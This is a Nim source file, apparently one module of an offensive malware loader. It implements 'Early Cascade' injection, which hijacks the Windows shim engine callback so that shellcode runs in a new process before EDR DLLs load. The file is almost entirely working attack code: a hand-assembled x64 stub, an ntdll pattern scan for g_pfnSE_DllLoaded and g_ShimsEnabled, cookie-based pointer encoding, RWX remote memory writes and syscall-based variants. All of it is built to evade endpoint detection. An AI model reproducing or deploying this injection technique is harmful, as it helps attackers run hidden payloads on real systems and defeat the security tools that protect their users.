#═══════════════════════════════════════════════════════════════
# EARLY CASCADE INJECTION - Shim Engine Callback Hijack
#═══════════════════════════════════════════════════════════════
# Hijacks the Windows Shim Engine callback (g_pfnSE_DllLoaded)
# to execute shellcode BEFORE EDR DLLs load during process
# initialization. Shellcode runs during the DLL loading phase,
# before any EDR hooks are installed.
#
# How it works:
#  1. Spawn target process suspended with CFG disabled
#  2. Allocate memory in remote process for stub + shellcode
#  3. Scan ntdll to resolve g_pfnSE_DllLoaded and g_ShimsEnabled
#  4. Patch cascade stub with payload address, g_ShimsEnabled,
#     NtQueueApcThread, and context pointers
#  5. Write stub + shellcode to remote process
#  6. Enable shim engine (g_ShimsEnabled = 1) in remote process
#  7. Encode stub address and write to g_pfnSE_DllLoaded
#  8. Resume thread — shellcode executes before EDR DLL loads
#
# Important implementation notes:
#  - Child process MUST be spawned with CFG disabled (mitigation policy)
#    otherwise the shim engine callback dispatch triggers CFG violation
#  - Pointer encoding uses SharedUserData cookie (0x7FFE0330), NOT the
#    per-process cookie. Read as uint32 to avoid sign-extension.
#  - No CreateRemoteThread — uses APC via shim engine callback
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_EARLY_CASCADE:
    import std/bitops

    # 66-byte x64 stub that queues an APC to execute the payload
    # Offsets: 16=payload_addr, 25=g_ShimsEnabled, 35=context, 49=NtQueueApcThread
    var cascade_stub_x64 = [
        byte 0x48, 0x83, 0xec, 0x38,                     # sub rsp, 38h
        0x33, 0xc0,                                       # xor eax, eax
        0x45, 0x33, 0xc9,                                 # xor r9d, r9d
        0x48, 0x21, 0x44, 0x24, 0x20,                     # and [rsp+38h+var_18], rax
        0x48, 0xba,                                       #
        0x88, 0x88, 0x88, 0x88, 0x88, 0x88, 0x88, 0x88,  # mov rdx, 8888888888888888h (payload addr)
        0xa2,                                             # (offset: 25)
        0x99, 0x99, 0x99, 0x99, 0x99, 0x99, 0x99, 0x99,  # mov ds:9999999999999999h, al (g_ShimsEnabled)
        0x49, 0xb8,                                       #
        0x77, 0x77, 0x77, 0x77, 0x77, 0x77, 0x77, 0x77,  # mov r8, 7777777777777777h (context)
        0x48, 0x8d, 0x48, 0xfe,                           # lea rcx, [rax-2]
        0x48, 0xb8,                                       #
        0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66,  # mov rax, 6666666666666666h (NtQueueApcThread)
        0xff, 0xd0,                                       # call rax
        0x33, 0xc0,                                       # xor eax, eax
        0x48, 0x83, 0xc4, 0x38,                           # add rsp, 38h
        0xc3                                              # retn
    ]

    proc resolveShimPointers(): (pointer, pointer) =
      ## Scan ntdll from RtlQueryDepthSList for g_pfnSE_DllLoaded and g_ShimsEnabled
      ## ntdll is mapped at the same address across processes, so local scan is valid
      var
        g_ShimsEnabled, g_pfnSE_DllLoaded: pointer
        tmp: pointer
        i: int
        offset: uint

      tmp = GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlQueryDepthSList")

      # Scan until end of LdrpInitShimEngine (two 0xccc3 function boundaries)
      while (i != 2):
        if cast[ptr uint16](tmp)[] == 0xccc3:
          i += 1
        tmp = cast[pointer](cast[uint](tmp) + 1)

      # Scan until 0x488b3d: mov rdi, qword [rel g_pfnSE_DllLoaded]
      while ((cast[ptr uint32](tmp)[] and 0xFFFFFF) != 0x3d8b48):
        tmp = cast[pointer](cast[uint](tmp) + 1)

      # g_pfnSE_DllLoaded offset (RIP-relative)
      offset = cast[ptr uint32](cast[uint](tmp) + 3)[]
      g_pfnSE_DllLoaded = cast[pointer](cast[uint](tmp) + offset + 7)

      # Scan until 0x443825: cmp byte [rel g_ShimsEnabled], r12b
      while ((cast[ptr uint32](tmp)[] and 0xFFFFFF) != 0x253844):
        tmp = cast[pointer](cast[uint](tmp) + 1)

      # g_ShimsEnabled offset (RIP-relative)
      offset = cast[ptr uint32](cast[uint](tmp) + 3)[]
      g_ShimsEnabled = cast[pointer](cast[uint](tmp) + offset + 7)

      return (g_pfnSE_DllLoaded, g_ShimsEnabled)

    proc sysEncodeFnPointer(fnPointer: uint): pointer =
      ## Encode function pointer using SharedUserData cookie (EncodeSystemPointer)
      ## Cookie at 0x7ffe0330 (KUSER_SHARED_DATA.Cookie)
      ## IMPORTANT: Read as uint32 to avoid sign-extension when converting to uint64.
      ## winim's ULONG is int32 — if bit 31 is set, .uint sign-extends to 64 bits, corrupting the XOR.
      let cookie32 = cast[ptr uint32](0x7ffe0330)[]
      let cookie64 = cookie32.uint  # Zero-extends uint32 → uint64
      let rotateAmount = cast[int](cookie32 and 0x3f)
      return cast[pointer]((cookie64 xor fnPointer).rotateRightBits(rotateAmount))

    proc cascadeInject(hProcess: HANDLE, hThread: HANDLE, shellcode: openArray[byte]): bool =
      ## Main Early Cascade injection orchestration
      ## Receives process/thread handles from execution.nim (reuses PPID spoofing/BNDM)
      var
        memory: pointer
        g_Value: pointer
        length: int
        offset: int

      length = sizeof(cascade_stub_x64) + shellcode.len

      # Step 1: Allocate remote memory for stub + payload
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var baseAddr: PVOID = nil
        var regionSize: SIZE_T = cast[SIZE_T](length)

        let status = NtAllocateVirtualMemory(
          hProcess,
          addr baseAddr,
          0,
          addr regionSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_EXECUTE_READWRITE
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed: {status:#x}"
          return false

        memory = baseAddr
        when defined(VERBOSE):
          echo &"[+] NtAllocateVirtualMemory: {cast[uint](memory).toHex} ({length} bytes)"
      else:
        memory = VirtualAllocEx(
          hProcess, nil, length, MEM_RESERVE or MEM_COMMIT, PAGE_EXECUTE_READWRITE
        )
        if memory == nil:
          when defined(VERBOSE):
            echo &"[!] VirtualAllocEx failed: {GetLastError().toHex}"
          return false

        when defined(VERBOSE):
          echo &"[+] VirtualAllocEx: {cast[uint](memory).toHex} ({length} bytes)"

      # Step 2: Resolve g_pfnSE_DllLoaded and g_ShimsEnabled locally
      var (g_pfnSE_DllLoaded, g_ShimsEnabled) = resolveShimPointers()
      when defined(VERBOSE):
        echo &"[i] g_ShimsEnabled:    {cast[uint](g_ShimsEnabled).toHex}"
        echo &"[i] g_pfnSE_DllLoaded: {cast[uint](g_pfnSE_DllLoaded).toHex}"

      # Step 3: Patch stub offsets
      # Offset 16: payload address (stub + sizeof stub = where payload will be written)
      g_Value = cast[pointer](cast[uint](memory) + sizeof(cascade_stub_x64).uint)
      copyMem(cascade_stub_x64[16].addr, g_Value.addr, sizeof(pointer))

      # Offset 25: g_ShimsEnabled address (to reset after callback fires)
      copyMem(cascade_stub_x64[25].addr, g_ShimsEnabled.addr, sizeof(pointer))

      # Offset 35: context pointer (nil for shellcode-only injection)
      g_Value = nil
      copyMem(cascade_stub_x64[35].addr, g_Value.addr, sizeof(pointer))

      # Offset 49: NtQueueApcThread address
      g_Value = cast[pointer](GetProcAddress(GetModuleHandle("ntdll.dll"), "NtQueueApcThread"))
      copyMem(cascade_stub_x64[49].addr, g_Value.addr, sizeof(pointer))

      # Step 4: Write stub to remote process
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var bytesWritten: SIZE_T
        var writeStatus = NtWriteVirtualMemory(
          hProcess,
          cast[PVOID](cast[uint](memory) + offset.uint),
          cascade_stub_x64[0].addr,
          cast[SIZE_T](sizeof(cascade_stub_x64)),
          addr bytesWritten
        )
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (stub) failed: {writeStatus:#x}"
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          cast[LPVOID](cast[uint](memory) + offset.uint),
          cascade_stub_x64[0].addr,
          sizeof(cascade_stub_x64),
          nil,
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (stub) failed: {GetLastError().toHex}"
          return false

      # Step 5: Write payload after stub
      offset += sizeof(cascade_stub_x64)
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var payloadBytesWritten: SIZE_T
        writeStatus = NtWriteVirtualMemory(
          hProcess,
          cast[PVOID](cast[uint](memory) + offset.uint),
          unsafeAddr shellcode[0],
          cast[SIZE_T](shellcode.len),
          addr payloadBytesWritten
        )
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (payload) failed: {writeStatus:#x}"
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          cast[LPVOID](cast[uint](memory) + offset.uint),
          unsafeAddr shellcode[0],
          shellcode.len,
          nil,
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (payload) failed: {GetLastError().toHex}"
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote stub + payload ({length} bytes) to remote process"

      # Step 6: Enable shim engine in remote process (g_ShimsEnabled = 1)
      var shimEnabled: byte = 1
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var shimBytesWritten: SIZE_T
        writeStatus = NtWriteVirtualMemory(
          hProcess,
          g_ShimsEnabled,
          addr shimEnabled,
          cast[SIZE_T](sizeof(byte)),
          addr shimBytesWritten
        )
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (g_ShimsEnabled) failed: {writeStatus:#x}"
          return false
      else:
        if WriteProcessMemory(
          hProcess, g_ShimsEnabled, addr shimEnabled, sizeof(byte), nil
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (g_ShimsEnabled) failed: {GetLastError().toHex}"
          return false

      # Step 7: Change protection on g_pfnSE_DllLoaded (.mrdata section is read-only after init)
      var oldProtect: DWORD
      discard VirtualProtectEx(hProcess, g_pfnSE_DllLoaded, sizeof(PVOID), PAGE_READWRITE, addr oldProtect)

      # Step 8: Encode stub address and write to g_pfnSE_DllLoaded
      g_Value = sysEncodeFnPointer(cast[uint](memory))

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var callbackBytesWritten: SIZE_T
        writeStatus = NtWriteVirtualMemory(
          hProcess,
          g_pfnSE_DllLoaded,
          g_Value.addr,
          cast[SIZE_T](sizeof(PVOID)),
          addr callbackBytesWritten
        )
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (g_pfnSE_DllLoaded) failed: {writeStatus:#x}"
          return false
      else:
        if WriteProcessMemory(
          hProcess, g_pfnSE_DllLoaded, g_Value.addr, sizeof(PVOID), nil
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (g_pfnSE_DllLoaded) failed: {GetLastError().toHex}"
          return false

      # Restore original protection
      var dummy: DWORD
      discard VirtualProtectEx(hProcess, g_pfnSE_DllLoaded, sizeof(PVOID), oldProtect, addr dummy)

      # Step 9: Resume thread — shim engine callback fires before EDR loads
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let resumeStatus = NtResumeThread(hThread, nil)
        if resumeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtResumeThread failed: {resumeStatus:#x}"
          return false
      else:
        if ResumeThread(hThread) == cast[DWORD](-1):
          when defined(VERBOSE):
            echo &"[!] ResumeThread failed: {GetLastError().toHex}"
          return false

      when defined(VERBOSE):
        echo "[+] Early Cascade injection complete — shellcode executes before EDR DLLs load"

      return true
